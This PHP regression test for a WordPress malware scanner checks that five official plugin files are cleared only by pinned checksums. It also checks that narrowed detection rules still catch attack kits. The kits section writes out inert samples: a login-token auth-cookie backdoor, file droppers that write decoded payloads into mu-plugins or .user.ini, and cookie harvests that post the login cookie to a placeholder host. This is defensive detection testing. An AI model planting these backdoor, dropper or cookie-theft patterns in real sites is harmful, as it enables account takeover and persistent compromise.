<?php
/**
 * Five official plugin files that trip gated rules, and the kits that got
 * through when the rules were loosened to let those five pass.
 *
 * scripts/plugin_gate.py failed on 4.40.0 and the 4.40.1 candidate on five
 * files from wordpress.org zips:
 *
 *   copy-delete-posts 1.6.0   post/handler.php            self_healing_dropper     critical
 *   kivicare 4.5.6            .../api/AuthController.php  session_cookie_harvest   critical
 *   wp-travel-engine 6.9.3    .../Post/Customer.php       auth_cookie_from_request critical
 *   wp-travel-engine 6.9.3    .../user-functions.php      auth_cookie_from_request critical
 *   cookie-law-info 3.6.0     lite/admin/class-admin.php  charmap_obfuscation      high
 *
 * 458fda1 answered that by narrowing the four rules. Every narrowing was a way
 * out (tests/probes/probe_gate_fp_bypass.php): a login-token kit passed by
 * naming its parameter redirect_to, or by adding one delete_post_meta() call;
 * a dropper by putting '.css' or '.user.ini' in a variable and then including
 * or renaming the file; a cookie harvest by writing AND in capitals.
 *
 * The rules were not the fault. The product already leaves these files alone,
 * by sha256 (OfficialChecksums, SERV-46). The gate did not see that because it
 * fetched the checksum lists live and the fetch failed: the repo's Windows PHP
 * has no CA bundle, and in docker the count moved with the network. The gate
 * now uses pinned hashes (tests/gate/official-sums.tsv).
 *
 * So: the rules still match these five files, the checksum still clears them,
 * and nothing but those exact bytes at that path in that release is cleared.
 *
 * The files are committed gzipped under fixtures/gate-fp, byte-for-byte from
 * the zip, and checked against MANIFEST.tsv before use.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once $ctx['repo'] . '/backend/lib/OfficialChecksums.php';

$sandbox = str_replace('\\', '/', $ctx['sandbox']);
$R = $sandbox . '/gatefp/home/acct/public_html';
$put = function (string $rel, string $c) use ($R): string {
    @mkdir(dirname("$R/$rel"), 0777, true);
    file_put_contents("$R/$rel", $c);
    return "$R/$rel";
};
$names = function (string $p): array {
    $c = (string) file_get_contents($p);
    $out = [];
    foreach ([false, true] as $kitOnly) {
        $h = Heuristics::evaluate($p, $c, $kitOnly);
        if ($h) { $out[] = $h['name']; foreach ($h['also'] ?? [] as $a) { $out[] = $a; } }
    }
    return array_values(array_unique($out));
};
$tsv = function (string $f): array {
    $out = [];
    foreach ((array) @file($f, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES) as $l) {
        if ($l[0] !== '#') { $out[] = explode("\t", $l); }
    }
    return $out;
};

// The product's checksum cache, seeded as the gate seeds it. No network.
$sums = $sandbox . '/gatefp-sums';
putenv('SG_PLUGIN_SUMS_CACHE=' . $sums);
putenv('SG_WPORG_DL=file:///nonexistent-sg-gate');
putenv('SG_WPORG_API=file:///nonexistent-sg-gate');
$lists = [];
foreach ($tsv($ctx['repo'] . '/tests/gate/official-sums.tsv') as [$slug, $ver, $rel, $sha]) {
    $lists[$slug][$ver][$rel][] = $sha;
}
foreach ($lists as $slug => $vers) {
    foreach ($vers as $ver => $l) {
        @mkdir("$sums/$slug", 0777, true);
        file_put_contents("$sums/$slug/$ver.json", json_encode($l));
    }
}
OfficialChecksums::reset();

// ── The five official files ─────────────────────────────────────────────────
$dir = $ctx['repo'] . '/tests/fixtures/gate-fp';
$rows = $tsv($dir . '/MANIFEST.tsv');
t_eq(5, count($rows), 'all five files that failed the gate are in the regression corpus');

$official = [];   // [path, rule]
$refused  = [];   // [path, rule, label]: must still be a finding
foreach ($rows as [$slug, $ver, $rel, $sha, $bytes, $rule]) {
    $c = (string) @gzdecode((string) @file_get_contents("$dir/$slug-$ver/$rel.gz"));
    t_eq($sha, hash('sha256', $c), "$slug $ver $rel is the unedited wordpress.org file");
    t_eq([$sha], $lists[$slug][$ver][$rel] ?? null, "$slug $ver $rel is pinned for the gate by that same hash");
    $hdr = "<?php\n/*\nPlugin Name: Gate copy\nVersion: $ver\n*/\n";
    $put("wp-content/plugins/$slug/$slug.php", $hdr);
    $p = $put("wp-content/plugins/$slug/$rel", $c);
    // charmap_obfuscation was narrowed on purpose (2026-12-15): it now asks
    // that the substitution, the long literal and the call be one chain, and
    // this file's three are unrelated (a str_replace() on $tag at line 1015,
    // an SVG data URI at 472, new $class_name() at 226), as in the theme
    // wizard on production. The chains it must still catch, and the near
    // misses, are in tests/test_charmap_bound.php.
    $narrowed = $rule === 'charmap_obfuscation';
    if ($narrowed) {
        t_ok(!in_array($rule, $names($p), true),
             "$rule no longer matches $slug $rel: its three parts do not belong together");
    } else {
        $official[] = [$p, $rule];
        t_ok(in_array($rule, $names($p), true),
             "$rule still matches $slug $rel: the rule was not loosened to make an official file pass");
    }
    t_eq("plugin $slug $ver", OfficialChecksums::verify($p, $c),
         "the checksum clears $slug $ver $rel, so the scanner does not quarantine a customer's plugin");

    // One added byte, a copy under another name, another release, another plugin.
    $alt = [
        'one byte was added'               => ["site1/wp-content/plugins/$slug", $ver, $rel, $c . "\n"],
        'it sits at a path not pinned'     => ["site2/wp-content/plugins/$slug", $ver, dirname($rel) . '/wp-cache-x.php', $c],
        'the plugin claims another release' => ["site3/wp-content/plugins/$slug", '9.9.9', $rel, $c],
    ];
    foreach ($alt as $why => [$base, $v, $r2, $body]) {
        $put("$base/$slug.php", str_replace("Version: $ver", "Version: $v", $hdr));
        $q = $put("$base/$r2", $body);
        t_eq(null, OfficialChecksums::verify($q, $body), "$slug $rel is not cleared when $why");
        if (!$narrowed) { $refused[] = [$q, $rule, "$slug $rel when $why"]; }
    }
}

// ── The kits the narrowed rules let through ─────────────────────────────────
// INERT: hooks nothing can reach, hosts that do not resolve, never executed.
$login = <<<'PHP'
<?php
add_action("init", function () {
  global $wpdb;
  if (empty($_GET["_wplogin"])) return;
  $uid = $wpdb->get_var($wpdb->prepare(
    "SELECT user_id FROM {$wpdb->usermeta} WHERE meta_key=%s AND meta_value=%s", "_wpl_token", $_GET["_wplogin"]));
  if (!$uid) return;
  wp_set_auth_cookie($uid, true);
  exit;
}, 1);
PHP;
$drop = function (string $read, string $target, string $then): string {
    return "<?php\nadd_action('init', function () {\n  \$raw = $read;\n  \$f = $target;\n"
         . "  file_put_contents(\$f, base64_decode(\$raw));\n  $then\n}, 1);\n";
};
$meta = "get_post_meta(1, '_theme_fragment', true)";
$post = "wp_remote_post('https://example.invalid/', ['body' => \$c]);\n";
$A = 'auth_cookie_from_request'; $D = 'self_healing_dropper'; $C = 'session_cookie_harvest';
$kits = [
    ['a login-token kit', $A, $login],
    ['a login-token kit whose parameter is named redirect_to', $A, str_replace('_wplogin', 'redirect_to', $login)],
    ['the same read from $_REQUEST', $A, str_replace('$_GET["_wplogin"]', '$_REQUEST["redirect_to"]', $login)],
    ['a login-token kit with a delete_post_meta() call added', $A,
     str_replace('  exit;', "  delete_post_meta(0, '_x');\n  exit;", $login)],
    ['a dropper that writes a .css variable and includes it', $D, $drop($meta, "WP_CONTENT_DIR . '/cache/f.css'", 'include $f;')],
    ['a dropper that writes a .css variable and renames it to .php', $D,
     $drop($meta, "WP_CONTENT_DIR . '/cache/f.css'", "rename(\$f, WP_CONTENT_DIR . '/mu-plugins/f.php');")],
    ['a dropper that writes .user.ini through a variable', $D, $drop("get_option('_frag')", "ABSPATH . '.user.ini'", '')],
    ['a dropper that appends .php to a .css variable', $D,
     "<?php\nfunction zq_d() { \$p = WP_CONTENT_DIR . '/a.css'; \$p .= '.php'; file_put_contents(\$p, get_option('zq_k')); }\n"],
    ['a cookie harvest', $C, "<?php\n\$c = \$_COOKIE[LOGGED_IN_COOKIE] ?? '';\n" . $post],
    ['a cookie harvest that writes AND in capitals', $C, "<?php\nif (\$_COOKIE[LOGGED_IN_COOKIE] AND 1) { curl_exec(\$ch); }\n"],
    ['a cookie harvest that assigns the cookie to itself first', $C,
     "<?php\n\$_COOKIE[LOGGED_IN_COOKIE] = \$c = \$_COOKIE[LOGGED_IN_COOKIE];\n" . $post],
    ['the character-map stealer', 'charmap_obfuscation',
     "<?php\n\$k = '" . str_repeat('Qx7pLm2vRt9z', 180) . "';\n\$f = str_replace(['a'], ['b'], \$k); \$f(\$k);\n"],
];
foreach ($kits as $i => [$label, $rule, $c]) {
    $refused[] = [$put("wp-content/plugins/zq/k$i.php", $c), $rule, $label];
}
foreach ($refused as [$p, $rule, $label]) {
    $got = $names($p);
    t_ok(in_array($rule, $got, true), "the scanner finds $label ($rule; got " . (implode(',', $got) ?: 'nothing') . ')');
    t_eq(null, OfficialChecksums::verify($p, (string) file_get_contents($p)), "and no checksum clears $label");
}

// ── The live monitor, through its own scan() (it does not carry charmap) ────
$win = DIRECTORY_SEPARATOR === '\\';
$py  = getenv('PYTHON_BIN') ?: ($win ? 'python' : 'python3');
$all = array_merge($official, $refused);
$list = $sandbox . '/gatefp.json';
file_put_contents($list, json_encode(array_column($all, 0)));
$pyf = $sandbox . '/gatefp_mon.py';
file_put_contents($pyf,
    "import importlib.util,json,sys\ns=importlib.util.spec_from_file_location('m',sys.argv[1])\nm=importlib.util.module_from_spec(s)\n"
  . "s.loader.exec_module(m)\nprint(json.dumps([(m.scan(p) or [''])[0] for p in json.load(open(sys.argv[2]))]))\n");
$out = @shell_exec(escapeshellarg($py) . ' ' . escapeshellarg($pyf) . ' ' . escapeshellarg($ctx['repo'] . '/backend/daemon/monitor.py')
     . ' ' . escapeshellarg($list) . ' 2>' . ($win ? 'NUL' : '/dev/null'));
$lines = array_values(array_filter(explode("\n", trim((string) $out))));
$theirs = $lines ? json_decode(end($lines), true) : null;
if (!is_array($theirs)) {
    echo "  (no Python to compare the monitor with: it runs in docker)\n";
} else {
    foreach ($all as $i => $row) {
        $m = (string) ($theirs[$i] ?? '?');
        if ($i < count($official)) {
            t_eq('', $m, 'the monitor leaves the official ' . basename($row[0]) . ' where it is');
        } elseif ($row[1] !== 'charmap_obfuscation') {
            t_eq('SG.WP.' . $row[1], $m, 'the monitor finds ' . $row[2]);
        }
    }
}
